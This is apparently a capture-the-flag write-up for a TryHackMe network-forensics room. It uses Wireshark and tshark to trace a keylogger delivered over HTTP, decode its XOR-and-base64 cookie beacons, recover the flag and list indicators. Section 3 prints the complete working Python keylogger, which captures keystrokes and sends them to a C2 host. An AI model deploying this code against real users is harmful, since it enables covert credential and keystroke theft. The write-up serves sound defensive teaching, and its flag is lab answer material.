# **Packed Light**

Room: https://tryhackme.com/room/hh-packedlight-02e5330c

Author: `xG//05t`  
Date: July 30, 2026

> **Note:** This document is written for educational purposes and covers analysis of a capture file supplied by the room. All hosts, addresses, and credentials below belong to the TryHackMe lab environment.

> **Note:** Every step here is performed inside Wireshark. The `tshark` equivalents are included at each stage for anyone who wants the same result from a shell, since `tshark` ships with Wireshark and reads the same dissectors.

# **Summary**

The room supplies a single capture, `traffic.pcapng`, from the Byte Lotus guest network. The capture contains a keylogger delivery and the keylogger's own exfiltration traffic.

Victim host `192.168.1.141` pulls a Python script from `34.41.103.191:8080`, which resolves in the `Host` header as `byte-lotus-hotel.thm`. The server is a stock `python -m http.server` instance, so the payload is served in cleartext and Wireshark can carve it straight out of the capture. That payload is the keylogger source, and it documents the entire covert channel: each keystroke is XOR encrypted, base64 encoded, and sent to the C2 in a `Cookie: hotel_sess_state=` header on an otherwise empty `GET /`.

Thirty of those beacons appear in the capture across 17.3 seconds. Reassembling the cookie values in frame order and reversing the encoding recovers the flag.

The cipher is broken by construction. The operator built a 25 byte XOR key, but the encryption function is called once per keystroke, so the payload is always a single byte and the key index `i % len(key)` is always zero. Only the first byte of the key, `H` at `0x48`, is ever applied. The whole scheme reduces to a static single byte XOR.

# **Attack Chain**

```
[victim 192.168.1.141]
      |
      |  (1) GET /temp/updates.py            frame 16
      v
[C2 34.41.103.191:8080   byte-lotus-hotel.thm   SimpleHTTP/0.6 Python/3.11.2]
      |
      |  (2) 200 OK  text/x-python  Content-Length: 1086     frame 18
      |      payload = pynput keylogger
      v
[keyboard listener running on victim]
      |
      |  (3) per keystroke:  XOR(key[0]=0x48)  ->  base64
      |  (4) GET /  with Cookie: hotel_sess_state=<b64>
      |      UA: ByteLotusClient/1.1
      |      30 requests, new TCP connection each time
      v
[reassemble cookies in frame order]
      |
      v
THM{V3r4_1s_w4tch1ng_0veR_y0u}
```

# **1. Capture Triage in Wireshark**

Open `traffic.pcapng` in Wireshark. The capture is 1348 frames and most of it is normal guest browsing over TLS, so the first task is finding the traffic that is not TLS.

Go to `Statistics` > `Protocol Hierarchy`. TLS on 443 and QUIC on UDP 443 dominate, but a block of plain HTTP is present underneath. Plain HTTP on a hotel guest network in 2026 is the anomaly worth pulling on.

Go to `Statistics` > `Conversations` and select the `TCP` tab. Click the `Packets` column header to sort. The conversations with `34.41.103.191` on port `8080` stand out for two reasons. The port is non standard, and there are dozens of separate short lived conversations to the same destination rather than one long session.

Apply this display filter to keep only that traffic:

```
tcp.port == 8080
```

Then narrow to the parsed HTTP layer:

```
http
```

Two shapes of request appear. One `GET /temp/updates.py` at frame 16, and a long run of `GET /` requests. Wireshark shows the `Host` header as `byte-lotus-hotel.thm:8080` on all of them.

`tshark` equivalent:

```
tshark -r traffic.pcapng -q -z conv,tcp
tshark -r traffic.pcapng -Y 'http.request' -T fields -e frame.number -e ip.dst -e http.host -e http.request.uri
```

# **2. Carving the Dropped Payload**

Select frame 16 and use `Follow` > `HTTP Stream`. Wireshark reassembles the request and the response body in one window:

```
GET /temp/updates.py HTTP/1.1
Host: byte-lotus-hotel.thm:8080
Connection: keep-alive
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/149.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8
Sec-GPC: 1
Accept-Language: en-US,en;q=0.6
Accept-Encoding: gzip, deflate

HTTP/1.0 200 OK
Server: SimpleHTTP/0.6 Python/3.11.2
Date: Wed, 17 Jun 2026 05:38:38 GMT
Content-type: text/x-python
Content-Length: 1086
Last-Modified: Wed, 17 Jun 2026 05:30:02 GMT
```

The `Server` banner confirms a stock Python `http.server` on the C2 side. The `User-Agent` on this request is a normal Chrome string, which separates the delivery from the beacons that follow.

To pull the file to disk rather than read it in the stream window, use `File` > `Export Objects` > `HTTP`. The object list shows `updates.py` against hostname `byte-lotus-hotel.thm:8080` with content type `text/x-python` at 1086 bytes. Select it and click `Save`.

`tshark` equivalent:

```
mkdir -p objects
tshark -r traffic.pcapng --export-objects http,objects
ls -l objects/
```

# **3. Reading the Keylogger**

The recovered `updates.py` is the full covert channel specification:

```python
import requests
import base64
from pynput import keyboard

C2_URL = "http://byte-lotus-hotel.thm:8080/"

def getkey():
    p1 = "H0t3lSt@ff0Nly"
    p2 = "K3epS3cr3t!"
    return p1 + p2

def xor(data: bytes, key: bytes) -> bytes:
    return bytes(b ^ key[i % len(key)] for i, b in enumerate(data))

def sendltr(character):
    raw_bytes = character.encode('utf-8')
    encrypted = xor(raw_bytes, getkey().encode('utf-8'))

    b64_string = base64.b64encode(encrypted).decode('utf-8')

    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) ByteLotusClient/1.1",
        "Cookie": f"hotel_sess_state={b64_string}"
    }
    try:
        requests.get(C2_URL, headers=headers, timeout=0.5)
    except:
        pass

def on_press(key):
    try:
        sendltr(key.char)
    except AttributeError:
        if key == keyboard.Key.space:
            sendltr(" ")
        elif key == keyboard.Key.enter:
            sendltr("\n")

print("[*] Byte Lotus Sync Service started...")
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
```

Four facts come out of this and drive the rest of the analysis.

The exfil key is `H0t3lSt@ff0NlyK3epS3cr3t!`.

The carrier is the `hotel_sess_state` cookie, one character per request.

The beacon `User-Agent` is `Mozilla/5.0 (Windows NT 10.0; Win64; x64) ByteLotusClient/1.1`, which is the signature `@0xMia` flagged. A real Chrome string never carries a custom product token appended that way.

`sendltr` is called from `on_press`, so `data` is always one byte. `enumerate` yields `i = 0` on the only iteration, and `key[0 % 25]` is `key[0]`. The remaining 24 bytes of the key are decorative.

> **Note:** `on_press` only forwards printable characters, space, and enter. Modifier and function keys raise `AttributeError` and are dropped, so the recovered stream is the literal typed text with no key state noise in it.

# **4. Isolating the Exfil Beacons**

Back in Wireshark, filter on the cookie name rather than the port. This survives the operator moving ports and drops the delivery request:

```
http.cookie contains "hotel_sess_state"
```

The `User-Agent` works as an independent filter and gives the same 30 frames, which is a useful cross check:

```
http.user_agent contains "ByteLotusClient"
```

The status bar reports `Displayed: 30`.

Note that each beacon uses a fresh source port and therefore a fresh TCP connection. Frame 391 is on source port `50436`, frame 428 on `57725`, then `59531` upward. This is why `Follow HTTP Stream` is not useful here. Following any one stream shows a single cookie and a single copy of the hotel landing page in response. The channel only makes sense across streams, not inside one.

The beacon request itself is minimal:

```
GET / HTTP/1.1
Host: byte-lotus-hotel.thm:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) ByteLotusClient/1.1
Accept-Encoding: gzip, deflate
Accept: */*
Connection: keep-alive
Cookie: hotel_sess_state=HA==
```

The C2 answers each one with the 5134 byte Byte Lotus landing page, `Content-type: text/html`. The response is cover. The data is entirely in the request.

Check the timing with `View` > `Time Display Format` > `Seconds Since Previous Displayed Packet`. Intervals run from 0.12 to 1.76 seconds across a 17.3 second span. That is human typing cadence, not a fixed interval beacon.

# **5. Extracting the Cookie Values**

With the 30 frames displayed, expand any one of them in the dissection pane to `Hypertext Transfer Protocol` > `Cookie: hotel_sess_state=...`. Right click the `Cookie` line and choose `Apply as Column`. Wireshark adds the cookie value as a sortable column across all displayed frames.

Now use `File` > `Export Packet Dissections` > `As CSV`. In the export dialog set `Packet Range` to `Displayed` and `All packets`. The resulting CSV holds the frame number and the cookie value for each of the 30 beacons in capture order.

Frame order is the reassembly order. Do not sort the cookie column before exporting, or the keystroke sequence is lost.

`tshark` equivalent, which skips the column step:

```
tshark -r traffic.pcapng -Y 'http.cookie contains "hotel_sess_state"' \
  -T fields -e frame.number -e http.cookie
```

# **6. Breaking the XOR**

Every cookie value is four base64 characters ending in `==`, which decodes to exactly one byte. Frame 391 carries `HA==`, which is `0x1c`. Frame 428 carries `AA==`, which is `0x00`.

`AA==` is the tell. A null ciphertext byte means plaintext equals key byte at that position. The second character of the flag is `H`, and `H` is `0x48`, which is `key[0]`. This confirms the single byte reduction predicted from the source, and it means the key is recoverable from the traffic alone even without the dropped script.

Applying `0x48` across the sequence:

```
frame   b64     hex    plain
391     HA==    0x1c   T
428     AA==    0x00   H
520     BQ==    0x05   M
585     Mw==    0x33   {
619     Hg==    0x1e   V
707     ew==    0x7b   3
740     Og==    0x3a   r
790     fA==    0x7c   4
815     Fw==    0x17   _
840     eQ==    0x79   1
868     Ow==    0x3b   s
907     Fw==    0x17   _
932     Pw==    0x3f   w
961     fA==    0x7c   4
990     PA==    0x3c   t
1019    Kw==    0x2b   c
1038    IA==    0x20   h
1056    eQ==    0x79   1
1076    Jg==    0x26   n
1094    Lw==    0x2f   g
1114    Fw==    0x17   _
1132    eA==    0x78   0
1150    Pg==    0x3e   v
1168    LQ==    0x2d   e
1190    Gg==    0x1a   R
1220    Fw==    0x17   _
1240    MQ==    0x31   y
1260    eA==    0x78   0
1278    PQ==    0x3d   u
1300    NQ==    0x35   }
```

# **7. Reassembly**

Pipe the `tshark` extraction straight into the decode:

```
tshark -r traffic.pcapng -Y 'http.cookie contains "hotel_sess_state"' -T fields -e http.cookie \
| sed 's/^hotel_sess_state=//' \
| python3 -c 'import sys, base64; print("".join(chr(base64.b64decode(l.strip())[0] ^ 0x48) for l in sys.stdin if l.strip()))'
```

The same result using the full key exactly as the malware applies it, which is worth running once to prove the equivalence:

```python
import base64

KEY = ("H0t3lSt@ff0Nly" + "K3epS3cr3t!").encode()

def xor(data: bytes, key: bytes) -> bytes:
    return bytes(b ^ key[i % len(key)] for i, b in enumerate(data))

cookies = [line.strip() for line in open("cookies.txt") if line.strip()]
print("".join(xor(base64.b64decode(c), KEY).decode() for c in cookies))
```

For a CyberChef path, paste the 30 base64 values one per line and build the recipe:

```
Fork              split delimiter \n, merge delimiter (empty)
From Base64
XOR               key H, scheme Standard, format UTF8
```

Output:

```
THM{V3r4_1s_w4tch1ng_0veR_y0u}
```

# **Flag**

```
THM{V3r4_1s_w4tch1ng_0veR_y0u}
```

# **Indicators**

```
C2 host          34.41.103.191:8080
C2 hostname      byte-lotus-hotel.thm
C2 server        SimpleHTTP/0.6 Python/3.11.2
victim           192.168.1.141
payload URI      /temp/updates.py
payload size     1086 bytes, text/x-python
beacon URI       /
beacon UA        Mozilla/5.0 (Windows NT 10.0; Win64; x64) ByteLotusClient/1.1
carrier          Cookie: hotel_sess_state=<base64>
XOR key          H0t3lSt@ff0NlyK3epS3cr3t!  (effective key 0x48)
capture window   Wed, 17 Jun 2026 05:38:38 to 05:39:08 UTC
```

Wireshark display filter that catches the channel in one line:

```
http.cookie contains "hotel_sess_state" || http.user_agent contains "ByteLotusClient"
```
